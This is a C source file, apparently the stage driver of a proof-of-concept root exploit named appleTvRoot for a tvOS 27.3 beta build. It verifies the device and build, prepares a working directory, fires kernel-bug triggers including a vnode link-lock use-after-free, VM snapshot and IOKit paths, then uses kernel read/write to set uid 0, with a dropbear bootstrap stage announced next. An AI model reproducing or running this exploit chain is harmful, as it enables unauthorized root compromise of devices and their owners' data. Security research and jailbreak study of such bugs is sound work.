/* runner.c - device check + stage driver for appleTvRoot */
#include "runner.h"
#include "krw.h"
#include "device_info.h"

#include <stdio.h>
#include <stdarg.h>
#include <string.h>
#include <stdlib.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <pthread.h>
#include <sys/sysctl.h>
#include <mach/mach.h>

static tvos_log_fn g_log = NULL;

void tvos_set_log(tvos_log_fn fn) { g_log = fn; }

void tvos_logf(const char *fmt, ...) {
    char buf[1024];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    if (g_log) g_log(buf);
    else fprintf(stderr, "%s\n", buf);
}

int tvos_check_device(void) {
    dev_t d;
    char machine[64] = {0}, osrel[64] = {0}, osver[64] = {0}, build[128] = {0};
    size_t l;

    l = sizeof(machine);  sysctlbyname("hw.machine", machine, &l, NULL, 0);
    l = sizeof(osrel);    sysctlbyname("kern.osrelease", osrel, &l, NULL, 0);
    l = sizeof(osver);    sysctlbyname("kern.osproductversion", osver, &l, NULL, 0);
    tvos_read_build(build, sizeof(build));

    tvos_logf("[dev] hw.machine      = %s", machine);
    tvos_logf("[dev] kern.osrelease  = %s (want Darwin 27.x)", osrel);
    tvos_logf("[dev] ProductVersion  = %s", osver);
    tvos_logf("[dev] ProductBuild    = %s (want 24K5286g)", build);
    tvos_logf("[dev] uid=%d euid=%d", getuid(), geteuid());

    if (strstr(osrel, "27.") == NULL) {
        tvos_logf("[!] not a Darwin 27 kernel - this PoC targets 27.3 beta 24K5286g");
        return -1;
    }
    if (strcmp(build, "24K5286g") != 0) {
        tvos_logf("[!] build mismatch: expected 24K5286g, got %s", build);
        tvos_logf("[!] continue anyway? the vnode link-lock UAF is fixed in release 24K312");
    }
    return 0;
}

/* Sandbox-safe scratch dir: tvOS/iOS apps cannot rely on "/tmp/vl" being the
 * right (or even existing) path - TMPDIR always points at the container tmp. */
int tvos_workdir(char *buf, size_t n) {
    const char *t = getenv("TMPDIR");
    if (!t || !*t) t = "/tmp";
    char d[256];
    snprintf(d, sizeof(d), "%s/vl", t);
    if (mkdir(d, 0777) != 0 && errno != EEXIST) {
        tvos_logf("[vfs] mkdir %s failed: %s", d, strerror(errno));
        return -1;
    }
    char probe[300];
    snprintf(probe, sizeof(probe), "%s/.probe", d);
    int fd = open(probe, O_CREAT | O_RDWR | O_EXCL, 0600);
    if (fd < 0) {
        tvos_logf("[vfs] write probe %s failed: %s", probe, strerror(errno));
        snprintf(d, sizeof(d), "/tmp/vl");
        if (mkdir(d, 0777) != 0 && errno != EEXIST) {
            tvos_logf("[vfs] mkdir /tmp/vl failed: %s", strerror(errno));
            return -1;
        }
    } else {
        close(fd);
        unlink(probe);
    }
    snprintf(buf, n, "%s", d);
    tvos_logf("[vfs] workdir = %s", buf);
    return 0;
}

int tvos_run(int mode) {
    tvos_logf("=== appleTvRoot - tvOS 27.3 beta (24K5286g) root stage ===");
    if (tvos_check_device() != 0) return -1;

    struct krw k;
    if (krw_init(&k) != 0)
        tvos_logf("[!] krw_init: no kernel pointer leaked yet - triggers will supply it");

    int r = -1;
    if (mode == MODE_VNODE)      r = trigger_vnode_link_lock(mode);
    else if (mode == MODE_VMO)   r = trigger_vmo_snapshot(mode);
    else if (mode == MODE_IOKIT) r = trigger_iokit(mode);
    else {
        r = trigger_vnode_link_lock(0);
        if (r) r = trigger_vmo_snapshot(0);
        if (r) r = trigger_iokit(0);
    }

    if (r == 0) {
        tvos_logf("[+] kernel primitive won - escalating to root");
        if (krw_root(&k) == 0) {
            tvos_logf("[+] uid=0 (root) on tvOS 27.3 beta");
            tvos_logf("[+] dropbear/bootstrap stage comes next");
            return 0;
        }
        tvos_logf("[-] root stage failed");
    }
    tvos_logf("[-] no trigger won (r=%d) - iterate heap grooming on device", r);
    return r;
}